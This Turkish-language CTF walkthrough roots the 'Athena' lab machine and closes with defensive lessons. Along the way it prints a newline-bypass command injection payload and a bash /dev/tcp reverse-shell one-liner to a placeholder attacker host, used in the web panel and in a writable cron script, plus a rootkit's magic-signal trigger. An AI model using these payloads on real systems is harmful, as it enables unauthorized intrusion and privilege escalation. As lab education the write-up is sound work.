Bu writeup, **Athena** makinesini ilk erişimden root'a kadar baştan sona çözüyor. Zincir hem güzel hem öğretici: SMB üzerinde anonim erişimle bulduğum bir not beni gizli bir web paneline götürdü, oradaki **command injection** zafiyetini bir karakter filtresini atlatarak sömürdüm, **www-data**'dan **athena**'ya yazılabilir bir cron script'iyle geçtim ve son olarak athena'nın parolasız yükleyebildiği bir kernel modülünün aslında bir **Diamorphine rootkit** olduğunu fark edip gizli backdoor'unu tetikleyerek root oldum.

Her adımda sadece ne yaptığımı değil, neden işe yaradığını da yazdım — asıl öğrenilen kısım orası.

> Not:Buradaki tekniklerin tamamı yalnızca yetkili olduğun, izinli lab/CTF sistemlerinde denenmelidir.

| Alan | Değer |
| --- | --- |
| Host adı | routerpanel |
| İşletim sistemi | Linux (Ubuntu · Samba 4.15.13) |
| Giriş noktası | Command Injection (`/myrouterpanel/ping.php`) |
| Yatay geçiş | Yazılabilir cron script'i |
| Root yöntemi | Diamorphine LKM rootkit (`kill -57`) |

**Saldırı zinciri:**

1. Keşif → açık portlar (22, 80, 139/445)
2. SMB enumeration → `public` share'inde ipucu notu → `/myrouterpanel`
3. Command injection (filtre bypass `%0A`) → `www-data`
4. Yazılabilir `backup.sh` + cron → `athena`
5. `sudo insmod` + Diamorphine rootkit (`kill -57`) → `root`

## 1. Keşif

Her zamanki gibi bir `nmap` taramasıyla başladım:

```bash
nmap -sC -sV -p- <hedef-ip>
```

![Nmap taraması](assets/img/ctf/athena/nmap.png)

Dört port karşıma çıktı: **22 (SSH)**, **80 (HTTP, Apache 2.4.41)** ve **139/445 (SMB)**. HTTP başlığı dikkat çekiciydi: *"Athena – Gods of olympus"*. SSH için elimde kimlik bilgisi yoktu, o yüzden önce 80 portundaki siteye baktım ama işe yarar bir şey bulamadım. Bir dizin taraması da denedim, oradan da sonuç çıkmadı:

```bash
gobuster dir -u http://<hedef-ip>/ -w /usr/share/wordlists/dirb/common.txt
```

Web tarafı çıkmaz sokak olunca dikkatimi SMB'ye çevirdim.

## 2. SMB Enumeration

445 portunda Samba çalışıyordu. Önce `enum4linux-ng` ile anonim (null session) bir keşif yaptım:

```bash
enum4linux-ng -A <hedef-ip>
```

Null session'a izin veriliyordu ve `public` adında okunabilir bir Disk share vardı. Aynısını `smbclient -L` ile de teyit ettim:

```bash
smbclient -L //<hedef-ip> -N
```

![SMB share listesi](assets/img/ctf/athena/smbclient.png)

Anonymous login başarılıydı; sistem de `Samba 4.15.13-Ubuntu` üzerinde çalışıyordu. `public` share'ine anonim olarak bağlandım:

```bash
smbclient //<hedef-ip>/public -N
```

İçinde `msg_for_administrator.txt` adında bir not buldum. İndirip okuduğumda, yöneticiye yeni bir "Ping" uygulamasının **`/myrouterpanel`** yolunda bırakıldığını söylüyordu — altındaki imza da bir sonraki kullanıcımızı ele veriyordu: *Athena, Intern*.

![Yöneticiye bırakılan not](assets/img/ctf/athena/msg_for_admin.png)

> **Ders:** Null session ile erişilebilen SMB share'leri çoğu zaman bir sonraki adımın ipucunu barındırır. `public`, `shared`, `backup` gibi share'leri her zaman kontrol et.

## 3. İlk Erişim — Command Injection

`http://<hedef-ip>/myrouterpanel` adresine gittiğimde karşıma bir **ping paneli** çıktı. Bir IP girip ping atabiliyordunuz — bu da arka planda çalışan bir `ping` komutu olduğu anlamına geliyordu. Aklıma hemen **command injection** geldi.

![Ping Tool paneli](assets/img/ctf/athena/ping-tool.png)

Birkaç deneme yaptıktan sonra bir filtreyle karşılaştım: `;`, `&`, `|` karakterlerine izin verilmiyordu. Arka plandaki `ping.php` mantığı kabaca şöyle bir şeydi:

```php
$ip  = $_GET['ip'];
$ilk = explode("\n", $ip)[0];           // doğrulama yalnızca ilk satıra bakıyor
if (containsMaliciousCharacters($ilk)) {
    echo "Attempt hacking!";
    exit;
}
$cmd = "ping -c 4 " . $ip;               // komuta ise girdinin tamamı gidiyor
$output = shell_exec($cmd);
```

Yani basit bir **blacklist** vardı — ve blacklist'ler neredeyse her zaman eksiktir. İsteği Burp ile yakalayıp Intruder'a attım ve **PayloadsAllTheThings** command injection cheatsheet'inden faydalanarak **`%0A` (newline)** karakteriyle filtreyi atlattım. `%0Acat%20/etc/passwd` denememde dönen cevap içinde `/etc/passwd` satırlarını görünce RCE'nin çalıştığı netleşti:

![Burp Intruder ile %0A bypass ve /etc/passwd çıktısı](assets/img/ctf/athena/burp-intruder.png)

**Neden çalışıyor?** Doğrulama girdinin yalnızca ilk satırına (IP kısmına) bakıyor; `%0A` ile komutu yeni bir satıra geçirince ikinci satır hiç denetlenmeden `ping` ile aynı `shell_exec` içinde çalışıyor. `$ip` tırnak içinde de olmadığı için newline, bash açısından tıpkı `;` gibi bir komut ayracı:

```
ping -c 4 127.0.0.1
<komutun>
```

İlk satır denetimini `%0A` ile aştıktan sonra yeni satırda klasik bash reverse shell'ini gönderdim — ikinci satır denetlenmediği için yasaklı karakterler (`&` dahil) burada sorun çıkarmadı:

```bash
bash -i >& /dev/tcp/<kali-ip>/<port> 0>&1
```

Dinleyicime shell düştü ve `www-data` kullanıcısı olarak sisteme ayak bastım.

> **Ders:** Girdi doğrulamada blacklist yerine whitelist kullanılmalı. IP bekleyen bir alan için `filter_var($ip, FILTER_VALIDATE_IP)` tek başına bu zafiyeti kapatırdı.

## 4. Yetki Yükseltme: www-data → athena

`www-data` olarak biraz keşif yaptıktan sonra bir yedekleme script'i buldum. İzinlerine baktığımda dosyanın sahibi `www-data`, yani **ben**'dim — demek ki içeriğini değiştirebiliyordum:

```bash
ls -la backup.sh
# -rwxr-xr-x 1 www-data athena 258 ... backup.sh
```

İçeriği `athena`'nın `notes` dizinini yedekleyen basit bir script'ti:

![backup.sh içeriği](assets/img/ctf/athena/backup.png)

```bash
#!/bin/bash
backup_dir_zip=~/backup
mkdir -p "$backup_dir_zip"
cp -r /home/athena/notes/* "$backup_dir_zip"
zip -r "$backup_dir_zip/notes_backup.zip" "$backup_dir_zip"
rm /home/athena/backup/*.txt
rm /home/athena/backup/*.sh
echo "Backup completed..."
```

Script `athena` kullanıcısı olarak belirli aralıklarla (cron) çalışıyordu. Bu da klasik bir "yazılabilir script + başka kullanıcının cron'u" senaryosu demek: script'e yazdığım her komut `athena` yetkisiyle çalışacaktı.

`pspy` ile cron'un çalıştığını doğruladıktan sonra script'in içine bir reverse shell satırı ekledim:

```bash
bash -i >& /dev/tcp/<kali-ip>/4445 0>&1
```

Cron bir sonraki sefer tetiklendiğinde dinleyicime `athena` olarak shell düştü.

> **Ders:** Bir kullanıcının çalıştırdığı script'ler başka kullanıcılar tarafından yazılabilir olmamalı. `pspy` ve `linpeas` bu tür zafiyetleri otomatik olarak işaretler.

## 5. Yetki Yükseltme: athena → root (Diamorphine Rootkit)

`athena` olduktan sonra her zaman yaptığım gibi `sudo -l` çalıştırdım. Parolasız (NOPASSWD) root olarak çalıştırabildiğim bir komut vardı ve oldukça sıra dışıydı:

![sudo -l çıktısı](assets/img/ctf/athena/sudo-l.png)

```
(root) NOPASSWD: /usr/sbin/insmod /mnt/.../secret/venom.ko
```

> **Not:** Buraya kadar olan zinciri kendim çözdüm. Bu son adım benim ilk defa karşılaştığım bir yetki yükseltme yöntemiydi; kernel modülünü analiz edip exploit'i tamamlarken yapay zekadan destek aldım ve öğrendiklerimi burada kendi kelimelerimle anlatıyorum.

**insmod ne yapıyor?** `insmod` bir **kernel modülü** yükler ve bu sudo kuralı sayesinde `athena` bunu parolasız **root** olarak yapabiliyor. Kernel modülü, kernel space'de root yetkisiyle kod çalıştırmak demektir.

Açıkçası bu noktaya kadar kernel modülleriyle ilgili neredeyse hiçbir şey bilmiyordum; buradan sonrasını adım adım araştırarak ve sorarak ilerledim. Araştırırken öğrendiğim ilk şey şu oldu: böyle bir kuralda akla gelen klasik yol modülü kendi zararlı modülünle değiştirmektir, ama burada izinler buna izin vermiyor — hem dosya hem de içinde bulunduğu klasör root'a ait, yazamıyorsun:

```bash
ls -la /mnt/.../secret/
# -rw-r--r-- 1 root root  504616 ... venom.ko   -> root'a ait, yazamam
# drwxr-xr-x 2 root root    4096 ... .           -> klasör root'a ait, içine dosya koyamam
```

Bunu deneyince şunu öğrendim: asıl vektör modülü değiştirmek değil, **modülün kendisinin ne yaptığını anlamakmış.** Modülü yükleyip (`sudo insmod`) world-readable olan `.ko` dosyasını Kali'ye kopyaladım ve **Ghidra** ile açtım. Araştırdıkça fonksiyon isimleri her şeyi ele verdi:

```
diamorphine_init
give_root
hacked_kill
hacked_getdents / hacked_getdents64
is_invisible
module_hide / module_show
```

Bu bir **Diamorphine** — açık kaynak, çok bilinen bir Linux kernel rootkit'i. "venom" adıyla yeniden adlandırılmış ama aynısı. Diamorphine, `kill` syscall'ını hook'layarak belirli bir **sihirli sinyal** gönderildiğinde `give_root` fonksiyonunu tetikler ve çağıran process'e root yetkisi verir.

Varsayılan Diamorphine bu sinyal için **64 (SIGSUPER)** kullanır. Ben de önce onu denedim:

```bash
kill -64 0
```

Ama bu komut reverse shell bağlantımı kopardı! Çünkü bu sürümde sinyal **değiştirilmişti** — 64 yakalanmadı, normal `kill`'e düştü ve `0` (tüm process grubu) hedefine gidip shell'imi öldürdü.

Doğru sinyali bulmak için Ghidra'da `hacked_kill` fonksiyonunu okudum:

![Ghidra — hacked_kill sinyal kontrolü](assets/img/ctf/athena/ghidra.png)

Karşılaştırma `0x39` ile yapılıyordu, yani **57**. Bu sinyal geldiğinde `give_root()` çağrılıp hemen `return 0` deniyor — yani sinyal hiçbir yere iletilmiyor:

```c
int hacked_kill(pt_regs *pt_regs) {
    int sig = (int)pt_regs->si;
    if (sig == 0x39) {        // 0x39 = 57
        give_root();          // <-- ROOT BURADA
        return 0;
    }
    ...
}
```

Sihirli sinyal **57 (0x39)** imiş, 64 değil. Doğru sinyalle (ve bu sefer güvenli bir şekilde, çünkü 57 yakalanıp hemen `return 0` dediği için hiçbir yere sinyal iletilmiyor):

```bash
kill -57 0
id
# uid=0(root) gid=0(root) groups=0(root)
```

Ve root oldum.

**Neden çalışıyor?** `give_root`, `kill` syscall'ını çağıran process'e (yani benim shell'ime) root cred'i veriyor. `kill -57` bash'in builtin komutu olduğu için sinyal doğrudan shell process'imden gönderiliyor ve root'u alan da o process oluyor.

> **Ders:** Bir kullanıcıya `insmod` gibi kernel modülü yükleme yetkisi vermek, pratikte ona root vermekle eşdeğerdir. Ayrıca tanımadığın bir binary'nin fonksiyon isimlerini (ör. `give_root`, `hacked_kill`) görünce önce Google'a bakmak, çoğu zaman onun bilinen bir araç olduğunu saniyeler içinde ortaya çıkarır.

## Çıkarımlar

- **Keşif her şeydir.** Web tarafı çıkmaz sokaktı ama SMB'deki küçük bir not tüm zinciri başlattı. Hiçbir servisi atlama.
- **Blacklist'ler güvenilmezdir.** Üç karakter engellendi ama `%0A` ile atlatıldı. Doğru savunma whitelist.
- **Yazılabilir + başkası tarafından çalıştırılan dosyalar** klasik bir privesc kaynağıdır — `linpeas`/`pspy` bunları yakalar.
- **Olağandışı `sudo` kuralları** (insmod gibi) neredeyse her zaman root'a giden yoldur.
- **Tanımadığın bir binary** → fonksiyon isimlerini oku, Google'la, gerekirse Ghidra ile tersine mühendislik yap.

## Savunma tarafı

- Ping paneli gibi komut çalıştıran alanlarda kullanıcı girdisini **whitelist** ile doğrulayın (`FILTER_VALIDATE_IP`), `shell_exec` yerine güvenli API'ler kullanın.
- SMB'de anonim (null session) erişimi kapatın, hassas share'leri kimlik doğrulamasının arkasına alın.
- Zamanlı görevlerde (cron) çalışan script'lerin yalnızca o kullanıcı tarafından yazılabilir olmasını sağlayın.
- Sıradan kullanıcılara `insmod` / `modprobe` gibi kernel modülü yükleme yetkisi **vermeyin**.

---

Bu makine, basit görünen zincirlerin nasıl root'a kadar gidebileceğini gösteren güzel bir örnekti. Linux yetki yükseltme konusunu daha derinlemesine incelemek istersen [Linux Privilege Escalation](https://www.burakbozkir.com/post.html?p=linux-privilege-escalation) yazıma göz atabilirsin.
